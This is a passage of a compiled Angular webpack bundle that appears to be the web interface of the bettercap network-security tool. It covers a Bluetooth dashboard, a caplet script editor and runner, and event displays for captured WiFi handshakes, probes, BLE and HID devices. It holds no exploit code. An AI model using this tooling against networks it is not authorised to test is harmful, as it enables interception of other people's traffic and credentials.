/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");




var BluetoothDashboardComponent = /** @class */ (function () {
    function BluetoothDashboardComponent(api, omnibar) {
        this.api = api;
        this.omnibar = omnibar;
        this.bluetooth = {};
        this.update(this.api.session);
    }
    BluetoothDashboardComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.subscription = this.api.onNewData.subscribe(function (session) {
            _this.update(session);
        });
    };
    BluetoothDashboardComponent.prototype.ngOnDestroy = function () {
        if (this.subscription) {
            this.subscription.unsubscribe();
        }
    };
    BluetoothDashboardComponent.prototype.run = function (command) {
        this.api.cmd(command);
    };
    BluetoothDashboardComponent.prototype.update = function (session) {
        this.bluetooth = (session && session.bluetooth) || {
            backend: {},
            controllers: [],
            br_devices: [],
            le_devices: [],
            gatt_profiles: [],
            android_captures: [],
            sniffers: [],
            plugins: []
        };
    };
    BluetoothDashboardComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-bluetooth-dashboard',
            template: __webpack_require__(/*! ./bluetooth-dashboard.component.html */ "./src/app/components/bluetooth-dashboard/bluetooth-dashboard.component.html"),
            styles: [__webpack_require__(/*! ./bluetooth-dashboard.component.scss */ "./src/app/components/bluetooth-dashboard/bluetooth-dashboard.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_2__["ApiService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_3__["OmniBarService"]])
    ], BluetoothDashboardComponent);
    return BluetoothDashboardComponent;
}());



/***/ }),

/***/ "./src/app/components/caplets/caplets.component.html":
/*!***********************************************************!*\
  !*** ./src/app/components/caplets/caplets.component.html ***!
  \***********************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"row\">\r\n  <div class=\"col-2 mod-nav\">\r\n    <div class=\"nav flex-column nav-pills\" id=\"v-pills-tab\" role=\"tablist\" aria-orientation=\"vertical\">\r\n\r\n      <a *ngIf=\"caplets.length == 0\" class=\"nav-link\">\r\n        Install \r\n      </a>\r\n\r\n      <a *ngIf=\"caplets.length > 0\" (click)=\"onUpdateAll()\" class=\"nav-link\" class=\"btn btn-sm btn-secondary\" style=\"margin:10px\">\r\n        <i class=\"fas fa-download\"></i>\r\n        Update All\r\n      </a>\r\n\r\n      <a \r\n         *ngFor=\"let cap of caplets | search: omnibar.query\" \r\n         (click)=\"curCap = cap; successMessage = ''; errorMessage = '';\"\r\n         class=\"nav-link\" [class.active]=\"curCap && curCap.name == cap.name\">\r\n        {{ cap.name.split('/').pop() }} <small class=\"text-muted\">{{ cap.size | size:0 }}</small>\r\n\r\n        <div *ngIf=\"curCap && curCap.name == cap.name && cap.scripts.length> 0\" style=\"padding-left:15px\">\r\n          <small *ngFor=\"let script of cap.scripts\" class=\"text-muted\">\r\n            {{ script.path.split('/').pop() }} {{ script.size | size:0 }}\r\n            <br/>\r\n          </small>\r\n        </div>\r\n      </a>\r\n      \r\n    </div>\r\n  </div>\r\n\r\n  <div class=\"col-10 mod-content\">\r\n    \r\n    <div *ngIf=\"caplets.length == 0\" class=\"container-fluid shadow-sm\">\r\n      <div class=\"row\">\r\n        <div class=\"col-12\">\r\n          <p class=\"mod-description\">\r\n            No caplets installed so far.\r\n          </p>\r\n        </div>\r\n      </div>\r\n      <div class=\"row\">\r\n        <div class=\"col-12\">\r\n          <button type=\"button\" class=\"btn btn-warning\" (click)=\"api.cmd('caplets.update')\">\r\n            <i class=\"fas fa-download\"></i>\r\n            Install\r\n          </button>\r\n          <br/>\r\n          <br/>\r\n        </div>\r\n      </div>\r\n    </div>\r\n\r\n    <div *ngIf=\"successMessage\" class=\"alert alert-dismissable fade show alert-success\" role=\"alert\">\r\n      {{ successMessage }}\r\n      <button type=\"button\" class=\"close\" data-dismiss=\"alert\" aria-label=\"Close\">\r\n        <span aria-hidden=\"true\">&times;</span>\r\n      </button>\r\n    </div>\r\n\r\n    <div *ngIf=\"errorMessage\" class=\"alert alert-dismissable fade show alert-danger\" role=\"alert\">\r\n      {{ errorMessage }}\r\n      <button type=\"button\" class=\"close\" data-dismiss=\"alert\" aria-label=\"Close\">\r\n        <span aria-hidden=\"true\">&times;</span>\r\n      </button>\r\n    </div>\r\n\r\n    <div *ngFor=\"let item of curScripts()\" class=\"container-fluid shadow-sm\">\r\n      <div class=\"row\">\r\n        <div class=\"col-12\">\r\n\r\n          <div class=\"btn-group\" style=\"width:100%; margin-bottom:10px\" role=\"group\">\r\n            <button class=\"btn btn-sm btn-dark\" (click)=\"saveCaplet(item)\" ngbTooltip=\"Save caplet code.\">\r\n              <i class=\"fas fa-save\"></i>\r\n            </button>\r\n            <button *ngIf=\"item.path.indexOf('.cap') != -1\" class=\"btn btn-sm btn-dark\" (click)=\"runCaplet(item)\" ngbTooltip=\"Run this caplet.\">\r\n              <i class=\"fas fa-play\"></i>\r\n            </button>\r\n            <input \r\n                 type=\"text\" \r\n                 class=\"form-control form-control-sm param-input disabled\" \r\n                 style=\"width:100%\"\r\n                 value=\"{{ item.path }}\" disabled readonly/>\r\n          </div>\r\n\r\n          <textarea \r\n            rows=\"{{ item.code.length <= 30 ? item.code.length : 30 }}\" \r\n            id=\"capCode{{ item.index }}\"\r\n            name=\"capCode{{ item.index }}\"\r\n            class=\"form-control param-input caplet\" required>{{ item.code.join(\"\\n\") }}</textarea>\r\n\r\n          <br/>\r\n        </div>\r\n\r\n      </div>\r\n\r\n  </div>\r\n</div>\r\n"

/***/ }),

/***/ "./src/app/components/caplets/caplets.component.scss":
/*!***********************************************************!*\
  !*** ./src/app/components/caplets/caplets.component.scss ***!
  \***********************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "*.nav-link {\n  cursor: pointer;\n}\n\n.nav-pills .nav-link {\n  border-radius: none;\n  border: none;\n  color: #fff;\n  font-size: 15px;\n  background-color: #32383e;\n}\n\n.nav-pills .nav-link.active, .nav-pills .show > .nav-link {\n  border-radius: 0;\n  border: none;\n  color: #aaa;\n  background-color: #212529;\n}\n\n.mod-nav {\n  margin-right: 0;\n  padding-right: 0;\n}\n\np.mod-description {\n  font-size: 1rem;\n}\n\ndiv.mod-content {\n  padding-top: 12px;\n  background-color: #212529;\n  color: #fff;\n}\n\ninput.param-input {\n  background-color: #333;\n  border: 1px solid #353535;\n  color: #aaa;\n}\n\ntextarea.caplet {\n  font-family: \"Roboto Mono\", monospace;\n  font-weight: 100;\n  font-size: 0.8rem;\n}\n\n\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbInNyYy9hcHAvY29tcG9uZW50cy9jYXBsZXRzL0Q6XFxiZXR0ZXJjYXBcXG1vZHVsZXNcXHVpXFx3ZWItc3JjL3NyY1xcYXBwXFxjb21wb25lbnRzXFxjYXBsZXRzXFxjYXBsZXRzLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL2NhcGxldHMvY2FwbGV0cy5jb21wb25lbnQuc2NzcyJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQTtFQUNFLGVBQUE7QUNDRjs7QURFQTtFQUNFLG1CQUFBO0VBQ0EsWUFBQTtFQUNBLFdBQUE7RUFDQSxlQUFBO0VBQ0EseUJBQUE7QUNDRjs7QURFQTtFQUNFLGdCQUFBO0VBQ0EsWUFBQTtFQUNBLFdBQUE7RUFDQSx5QkFBQTtBQ0NGOztBREVBO0VBQ0UsZUFBQTtFQUNBLGdCQUFBO0FDQ0Y7O0FERUE7RUFDRSxlQUFBO0FDQ0Y7O0FERUE7RUFDRSxpQkFBQTtFQUNBLHlCQUFBO0VBQ0EsV0FBQTtBQ0NGOztBREVBO0VBQ0Usc0JBQUE7RUFDQSx5QkFBQTtFQUNBLFdBQUE7QUNDRjs7QURFQTtFQUNFLHFDQUFBO0VBQ0EsZ0JBQUE7RUFDQSxpQkFBQTtBQ0NGIiwiZmlsZSI6InNyYy9hcHAvY29tcG9uZW50cy9jYXBsZXRzL2NhcGxldHMuY29tcG9uZW50LnNjc3MiLCJzb3VyY2VzQ29udGVudCI6WyIqLm5hdi1saW5rIHtcclxuICBjdXJzb3I6IHBvaW50ZXI7XHJcbn1cclxuXHJcbi5uYXYtcGlsbHMgLm5hdi1saW5rIHtcclxuICBib3JkZXItcmFkaXVzOiBub25lO1xyXG4gIGJvcmRlcjogbm9uZTtcclxuICBjb2xvcjogI2ZmZjtcclxuICBmb250LXNpemU6IDE1cHg7XHJcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMyMzgzZTtcclxufVxyXG5cclxuLm5hdi1waWxscyAubmF2LWxpbmsuYWN0aXZlLCAubmF2LXBpbGxzIC5zaG93ID4gLm5hdi1saW5rIHtcclxuICBib3JkZXItcmFkaXVzOiAwO1xyXG4gIGJvcmRlcjogbm9uZTtcclxuICBjb2xvcjogI2FhYTtcclxuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMjEyNTI5O1xyXG59XHJcblxyXG4ubW9kLW5hdiB7XHJcbiAgbWFyZ2luLXJpZ2h0OiAwO1xyXG4gIHBhZGRpbmctcmlnaHQ6IDA7XHJcbn1cclxuXHJcbnAubW9kLWRlc2NyaXB0aW9uIHtcclxuICBmb250LXNpemU6IDFyZW07XHJcbn1cclxuXHJcbmRpdi5tb2QtY29udGVudCB7XHJcbiAgcGFkZGluZy10b3A6IDEycHg7XHJcbiAgYmFja2dyb3VuZC1jb2xvcjogIzIxMjUyOTtcclxuICBjb2xvcjogI2ZmZjtcclxufVxyXG5cclxuaW5wdXQucGFyYW0taW5wdXQge1xyXG4gIGJhY2tncm91bmQtY29sb3I6ICMzMzM7XHJcbiAgYm9yZGVyOiAxcHggc29saWQgIzM1MzUzNTtcclxuICBjb2xvcjogI2FhYTtcclxufVxyXG5cclxudGV4dGFyZWEuY2FwbGV0IHtcclxuICBmb250LWZhbWlseTogXCJSb2JvdG8gTW9ub1wiLCBtb25vc3BhY2U7XHJcbiAgZm9udC13ZWlnaHQ6IDEwMDtcclxuICBmb250LXNpemU6IDAuOHJlbTtcclxufVxyXG4vKiMgc291cmNlTWFwcGluZ1VSTD1kYXRhOmFwcGxpY2F0aW9uL2pzb247YmFzZTY0LGV5SjJaWEp6YVc5dUlqb3pMQ0p6YjNWeVkyVnpJanBiSWk5VmMyVnljeTlsZG1sc2MyOWphMlYwTDBKaGFHRnRkWFF2VEdGaUwySmxkSFJsY21OaGNDOTFhUzl6Y21NdllYQndMMk52YlhCdmJtVnVkSE12WTJGd2JHVjBjeTlqWVhCc1pYUnpMbU52YlhCdmJtVnVkQzV6WTNOeklpd2ljM0pqTDJGd2NDOWpiMjF3YjI1bGJuUnpMMk5oY0d4bGRITXZZMkZ3YkdWMGN5NWpiMjF3YjI1bGJuUXVjMk56Y3lKZExDSnVZVzFsY3lJNlcxMHNJbTFoY0hCcGJtZHpJam9pUVVGQlFUdEZRVU5KTEdWQlFVRTdRVU5EU2pzN1FVUkZRVHRGUVVOSkxHMUNRVUZCTzBWQlEwRXNXVUZCUVR0RlFVTkJMRmRCUVVFN1JVRkRRU3hsUVVGQk8wVkJRMEVzZVVKQlFVRTdRVU5EU2pzN1FVUkZRVHRGUVVOSkxHZENRVUZCTzBWQlEwRXNXVUZCUVR0RlFVTkJMRmRCUVVFN1JVRkRRU3g1UWtGQlFUdEJRME5LT3p0QlJFZEJPMFZCUTBrc1pVRkJRVHRGUVVOQkxHZENRVUZCTzBGRFFVbzdPMEZFUjBFN1JVRkRTU3hsUVVGQk8wRkRRVW83TzBGRVIwRTdSVUZEU1N4cFFrRkJRVHRGUVVOQkxIbENRVUZCTzBWQlEwRXNWMEZCUVR0QlEwRktPenRCUkVkQk8wVkJRMGtzYzBKQlFVRTdSVUZEUVN4NVFrRkJRVHRGUVVOQkxGZEJRVUU3UVVOQlNqczdRVVJIUVR0RlFVTkpMSEZEUVVGQk8wVkJRMEVzWjBKQlFVRTdSVUZEUVN4cFFrRkJRVHRCUTBGS0lpd2labWxzWlNJNkluTnlZeTloY0hBdlkyOXRjRzl1Wlc1MGN5OWpZWEJzWlhSekwyTmhjR3hsZEhNdVkyOXRjRzl1Wlc1MExuTmpjM01pTENKemIzVnlZMlZ6UTI5dWRHVnVkQ0k2V3lJcUxtNWhkaTFzYVc1cklIdGNiaUFnSUNCamRYSnpiM0k2SUhCdmFXNTBaWEk3WEc1OVhHNWNiaTV1WVhZdGNHbHNiSE1nTG01aGRpMXNhVzVySUh0Y2JpQWdJQ0JpYjNKa1pYSXRjbUZrYVhWek9pQnViMjVsTzF4dUlDQWdJR0p2Y21SbGNqb2dibTl1WlR0Y2JpQWdJQ0JqYjJ4dmNqb2dJMlptWmp0Y2JpQWdJQ0JtYjI1MExYTnBlbVU2SURFMWNIZzdYRzRnSUNBZ1ltRmphMmR5YjNWdVpDMWpiMnh2Y2pvZ0l6TXlNemd6WlR0Y2JuMWNibHh1TG01aGRpMXdhV3hzY3lBdWJtRjJMV3hwYm1zdVlXTjBhWFpsTENBdWJtRjJMWEJwYkd4eklDNXphRzkzUGk1dVlYWXRiR2x1YXlCN1hHNGdJQ0FnWW05eVpHVnlMWEpoWkdsMWN6b2dNRHRjYmlBZ0lDQmliM0prWlhJNklHNXZibVU3WEc0Z0lDQWdZMjlzYjNJNklDTmhZV0U3WEc0Z0lDQWdZbUZqYTJkeWIzVnVaQzFqYjJ4dmNqb2dJekl4TWpVeU9UdGNibjFjYmx4dVhHNHViVzlrTFc1aGRpQjdYRzRnSUNBZ2JXRnlaMmx1TFhKcFoyaDBPaUF3TzF4dUlDQWdJSEJoWkdScGJtY3RjbWxuYUhRNklEQTdYRzU5WEc1Y2JuQXViVzlrTFdSbGMyTnlhWEIwYVc5dUlIdGNiaUFnSUNCbWIyNTBMWE5wZW1VNklERnlaVzA3WEc1OVhHNWNibVJwZGk1dGIyUXRZMjl1ZEdWdWRDQjdYRzRnSUNBZ2NHRmtaR2x1WnkxMGIzQTZJREV5Y0hnN1hHNGdJQ0FnWW1GamEyZHliM1Z1WkMxamIyeHZjam9nSXpJeE1qVXlPVHRjYmlBZ0lDQmpiMnh2Y2pvZ0kyWm1aanRjYm4xY2JseHVhVzV3ZFhRdWNHRnlZVzB0YVc1d2RYUWdlMXh1SUNBZ0lHSmhZMnRuY205MWJtUXRZMjlzYjNJNkl6TXpNenNnWEc0Z0lDQWdZbTl5WkdWeU9pQXhjSGdnYzI5c2FXUWdJek0xTXpVek5Uc2dYRzRnSUNBZ1kyOXNiM0k2SUNOaFlXRTdYRzU5WEc1Y2JuUmxlSFJoY21WaExtTmhjR3hsZENCN1hHNGdJQ0FnWm05dWRDMW1ZVzFwYkhrNklDZFNiMkp2ZEc4Z1RXOXVieWNzSUcxdmJtOXpjR0ZqWlR0Y2JpQWdJQ0JtYjI1MExYZGxhV2RvZERvZ01UQXdPMXh1SUNBZ0lHWnZiblF0YzJsNlpUb2dMamh5WlcwN1hHNTlYRzRpTENJcUxtNWhkaTFzYVc1cklIdGNiaUFnWTNWeWMyOXlPaUJ3YjJsdWRHVnlPMXh1ZlZ4dVhHNHVibUYyTFhCcGJHeHpJQzV1WVhZdGJHbHVheUI3WEc0Z0lHSnZjbVJsY2kxeVlXUnBkWE02SUc1dmJtVTdYRzRnSUdKdmNtUmxjam9nYm05dVpUdGNiaUFnWTI5c2IzSTZJQ05tWm1ZN1hHNGdJR1p2Ym5RdGMybDZaVG9nTVRWd2VEdGNiaUFnWW1GamEyZHliM1Z1WkMxamIyeHZjam9nSXpNeU16Z3paVHRjYm4xY2JseHVMbTVoZGkxd2FXeHNjeUF1Ym1GMkxXeHBibXN1WVdOMGFYWmxMQ0F1Ym1GMkxYQnBiR3h6SUM1emFHOTNJRDRnTG01aGRpMXNhVzVySUh0Y2JpQWdZbTl5WkdWeUxYSmhaR2wxY3pvZ01EdGNiaUFnWW05eVpHVnlPaUJ1YjI1bE8xeHVJQ0JqYjJ4dmNqb2dJMkZoWVR0Y2JpQWdZbUZqYTJkeWIzVnVaQzFqYjJ4dmNqb2dJekl4TWpVeU9UdGNibjFjYmx4dUxtMXZaQzF1WVhZZ2UxeHVJQ0J0WVhKbmFXNHRjbWxuYUhRNklEQTdYRzRnSUhCaFpHUnBibWN0Y21sbmFIUTZJREE3WEc1OVhHNWNibkF1Ylc5a0xXUmxjMk55YVhCMGFXOXVJSHRjYmlBZ1ptOXVkQzF6YVhwbE9pQXhjbVZ0TzF4dWZWeHVYRzVrYVhZdWJXOWtMV052Ym5SbGJuUWdlMXh1SUNCd1lXUmthVzVuTFhSdmNEb2dNVEp3ZUR0Y2JpQWdZbUZqYTJkeWIzVnVaQzFqYjJ4dmNqb2dJekl4TWpVeU9UdGNiaUFnWTI5c2IzSTZJQ05tWm1ZN1hHNTlYRzVjYm1sdWNIVjBMbkJoY21GdExXbHVjSFYwSUh0Y2JpQWdZbUZqYTJkeWIzVnVaQzFqYjJ4dmNqb2dJek16TXp0Y2JpQWdZbTl5WkdWeU9pQXhjSGdnYzI5c2FXUWdJek0xTXpVek5UdGNiaUFnWTI5c2IzSTZJQ05oWVdFN1hHNTlYRzVjYm5SbGVIUmhjbVZoTG1OaGNHeGxkQ0I3WEc0Z0lHWnZiblF0Wm1GdGFXeDVPaUJjSWxKdlltOTBieUJOYjI1dlhDSXNJRzF2Ym05emNHRmpaVHRjYmlBZ1ptOXVkQzEzWldsbmFIUTZJREV3TUR0Y2JpQWdabTl1ZEMxemFYcGxPaUF3TGpoeVpXMDdYRzU5SWwxOSAqLyIsIioubmF2LWxpbmsge1xuICBjdXJzb3I6IHBvaW50ZXI7XG59XG5cbi5uYXYtcGlsbHMgLm5hdi1saW5rIHtcbiAgYm9yZGVyLXJhZGl1czogbm9uZTtcbiAgYm9yZGVyOiBub25lO1xuICBjb2xvcjogI2ZmZjtcbiAgZm9udC1zaXplOiAxNXB4O1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzIzODNlO1xufVxuXG4ubmF2LXBpbGxzIC5uYXYtbGluay5hY3RpdmUsIC5uYXYtcGlsbHMgLnNob3cgPiAubmF2LWxpbmsge1xuICBib3JkZXItcmFkaXVzOiAwO1xuICBib3JkZXI6IG5vbmU7XG4gIGNvbG9yOiAjYWFhO1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMjEyNTI5O1xufVxuXG4ubW9kLW5hdiB7XG4gIG1hcmdpbi1yaWdodDogMDtcbiAgcGFkZGluZy1yaWdodDogMDtcbn1cblxucC5tb2QtZGVzY3JpcHRpb24ge1xuICBmb250LXNpemU6IDFyZW07XG59XG5cbmRpdi5tb2QtY29udGVudCB7XG4gIHBhZGRpbmctdG9wOiAxMnB4O1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMjEyNTI5O1xuICBjb2xvcjogI2ZmZjtcbn1cblxuaW5wdXQucGFyYW0taW5wdXQge1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzMzO1xuICBib3JkZXI6IDFweCBzb2xpZCAjMzUzNTM1O1xuICBjb2xvcjogI2FhYTtcbn1cblxudGV4dGFyZWEuY2FwbGV0IHtcbiAgZm9udC1mYW1pbHk6IFwiUm9ib3RvIE1vbm9cIiwgbW9ub3NwYWNlO1xuICBmb250LXdlaWdodDogMTAwO1xuICBmb250LXNpemU6IDAuOHJlbTtcbn1cblxuIl19 */"

/***/ }),

/***/ "./src/app/components/caplets/caplets.component.ts":
/*!*********************************************************!*\
  !*** ./src/app/components/caplets/caplets.component.ts ***!
  \*********************************************************/
/*! exports provided: CapletsComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "CapletsComponent", function() { return CapletsComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");





var CapletsComponent = /** @class */ (function () {
    function CapletsComponent(api, sortService, omnibar) {
        this.api = api;
        this.sortService = sortService;
        this.omnibar = omnibar;
        this.caplets = [];
        this.successMessage = '';
        this.errorMessage = '';
        this.curTab = 0;
        this.curCap = null;
        this.update(this.api.session);
    }
    CapletsComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.api.onNewData.subscribe(function (session) {
            _this.update(session);
        });
    };
    CapletsComponent.prototype.ngOnDestroy = function () {
    };
    CapletsComponent.prototype.onUpdateAll = function () {
        if (confirm("This will download the new caplets from github and overwrite the previously installed ones, continue?")) {
            this.api.cmd('caplets.update');
        }
    };
    CapletsComponent.prototype.runCaplet = function (cap) {
        var _this = this;
        this.api.cmd("include " + cap.path, true).subscribe(function (val) {
            _this.successMessage = cap.path + ' executed.';
        }, function (error) {
            _this.errorMessage = error.error;
        }, function () { });
    };
    CapletsComponent.prototype.saveCaplet = function (cap) {
        var _this = this;
        var code = $('#capCode' + cap.index).val();
        this.api.writeFile(cap.path, code).subscribe(function (val) {
            _this.successMessage = cap.path + ' saved.';
        }, function (error) {
            _this.errorMessage = error.error;
        }, function () { });
    };
    CapletsComponent.prototype.curScripts = function () {
        if (!this.curCap)
            return [];
        this.curCap.index = 0;
        var files = [this.curCap];
        for (var i = 0; i < this.curCap.scripts.length; i++) {
            var script = this.curCap.scripts[i];
            script.index = i + 1;
            files.push(script);
        }
        return files;
    };
    CapletsComponent.prototype.capletNeedsUpdate = function (newCaplet, existingCaplet) {
        if (!existingCaplet)
            return true;
        if (newCaplet.size != existingCaplet.size)
            return true;
        if (newCaplet.code.length != existingCaplet.code.length)
            return true;
        for (var i = 0; i < newCaplet.code.length; i++) {
            if (newCaplet.code[i] !== existingCaplet.code[i])
                return true;
        }
        return false;
    };
    CapletsComponent.prototype.update = function (session) {
        for (var i = 0; i < session.caplets.length; i++) {
            var cap = session.caplets[i];
            if (!this.curCap || this.curCap.name == cap.name) {
                if (this.capletNeedsUpdate(cap, this.curCap))
                    this.curCap = cap;
                break;
            }
        }
        this.sortService.sort(session.caplets, {
            field: 'name',
            direction: 'desc',
            type: ''
        });
        this.session = session;
        this.caplets = session.caplets;
    };
    CapletsComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-caplets',
            template: __webpack_require__(/*! ./caplets.component.html */ "./src/app/components/caplets/caplets.component.html"),
            styles: [__webpack_require__(/*! ./caplets.component.scss */ "./src/app/components/caplets/caplets.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_2__["ApiService"], _services_sort_service__WEBPACK_IMPORTED_MODULE_3__["SortService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__["OmniBarService"]])
    ], CapletsComponent);
    return CapletsComponent;
}());



/***/ }),

/***/ "./src/app/components/event/event.component.html":
/*!*******************************************************!*\
  !*** ./src/app/components/event/event.component.html ***!
  \*******************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<span [ngSwitch]=\"true\" class=\"event-data\">\r\n  <span *ngSwitchCase=\"event.tag == 'endpoint.new'\">\r\n    Detected <strong>{{ data.ipv4 }}</strong> \r\n    <span *ngIf=\"data.alias\" class=\"badge badge-pill badge-secondary\" style=\"margin-left: 5px\">{{ data.alias }}</span>\r\n    {{ data.mac | uppercase }} \r\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span>\r\n  </span>\r\n  <span *ngSwitchCase=\"event.tag == 'endpoint.lost'\">\r\n    Lost <strong>{{ data.ipv4 }}</strong> {{ data.mac | uppercase }} \r\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span>\r\n  </span>\r\n\r\n  <span *ngSwitchCase=\"event.tag == 'wifi.client.probe'\">\r\n    Station <strong>{{ data.mac | uppercase }}</strong> \r\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span> \r\n    <span *ngIf=\"data.alias\" class=\"badge badge-pill badge-secondary\">{{ data.alias }}</span>\r\n    is probing for <strong>{{ data.essid }}</strong>\r\n  </span>\r\n  <span *ngSwitchCase=\"event.tag == 'wifi.client.handshake'\">\r\n    Captured handshake for station <strong>{{ data.station }}</strong> \r\n    connecting to AP <strong>{{ data.ap }}</strong>\r\n  </span>\r\n  <span *ngSwitchCase=\"event.tag == 'wifi.client.new'\">\r\n    Detected client \r\n    <strong>{{ data.Client.mac | uppercase }}</strong>\r\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.Client.vendor }}</span> \r\n    <span *ngIf=\"data.Client.alias\" class=\"badge badge-pill badge-secondary\">{{ data.Client.alias }}</span>\r\n    for AP <strong>{{ data.AP.mac | uppercase }}</strong>\r\n  </span>\r\n  <span *ngSwitchCase=\"event.tag == 'wifi.client.lost'\">\r\n    Lost client \r\n    <strong>{{ data.Client.mac | uppercase }}</strong>\r\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.Client.vendor }}</span> \r\n    <span *ngIf=\"data.Client.alias\" class=\"badge badge-pill badge-secondary\">{{ data.Client.alias }}</span>\r\n    for AP <strong>{{ data.AP.mac | uppercase }}</strong>\r\n  </span>\r\n  <span *ngSwitchCase=\"event.tag == 'wifi.ap.new'\">\r\n    Detected <strong>{{ data.hostname }}</strong> \r\n    {{ data.mac | uppercase }}\r\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span> \r\n    with <strong>{{ data.encryption }}</strong> encryption and {{ data.clients.length }} clients\r\n  </span>\r\n  <span *ngSwitchCase=\"event.tag == 'wifi.ap.lost'\">\r\n    Lost <strong>{{ data.hostname }}</strong> \r\n    {{ data.mac | uppercase }}\r\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span>\r\n  </span>\r\n\r\n  <span *ngSwitchCase=\"event.tag == 'ble.device.new'\">\r\n    Detected <strong>{{ data.mac | uppercase }}</strong> \r\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span>: \r\n    <strong>flags</strong>: {{data.flags}},\r\n    <strong>connectable</strong>: {{data.connectable}}\r\n  </span>\r\n  <span *ngSwitchCase=\"event.tag == 'ble.device.lost'\">\r\n    Lost <strong>{{ data.mac | uppercase }}</strong> \r\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span>: \r\n    <strong>flags</strong>: {{data.flags}},\r\n    <strong>connectable</strong>: {{data.connectable}}\r\n  </span>\r\n  <span *ngSwitchCase=\"event.tag == 'ble.device.disconnected'\">\r\n  </span>\r\n  <span *ngSwitchCase=\"event.tag == 'ble.connection.timeout'\">\r\n    Timeout while connecting to <strong>{{ data.mac | uppercase }}</strong> \r\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span>: \r\n    <strong>flags</strong>: {{data.flags}},\r\n    <strong>connectable</strong>: {{data.connectable}}\r\n  </span>\r\n\r\n  <span *ngSwitchCase=\"event.tag == 'hid.device.new'\">\r\n    Detected {{data.type}} HID device <strong>{{ data.address | uppercase }}</strong>\r\n  </span>\r\n  <span *ngSwitchCase=\"event.tag == 'hid.device.lost'\">\r\n    Lost {{data.type}} HID device <strong>{{ data.address | uppercase }}</strong>\r\n  </span>\r\n\r\n  <span *ngSwitchCase=\"event.tag == 'sys.log'\">\r\n    <strong>{{ logLevel(data.Level) }}</strong>: {{ data.Message | unbash }}\r\n  </span>\r\n\r\n  <span *ngSwitchCase=\"event.tag.indexOf('mod.') == 0\">\r\n    {{ data }}\r\n  </span>\r\n\r\n  <span *ngSwitchCase=\"event.tag.indexOf('net.sniff.') == 0\">\r\n    {{ data.message | unbash }}\r\n  </span>\r\n\r\n  <span *ngSwitchDefault>\r\n    <span *ngFor=\"let item of data | keyvalue\" style=\"margin-left:2px\">\r\n      <span *ngIf=\"(item.value | json) != '{}'\">\r\n        <strong>{{ item.key }}</strong>: {{ item.value }}\r\n      </span>\r\n    </span>\r\n  </span>\r\n\r\n</span>\r\n"

/***/ }),

/***/ "./src/app/components/event/event.component.scss":
/*!*******************************************************!*\
  !*** ./src/app/components/event/event.component.scss ***!
  \*******************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

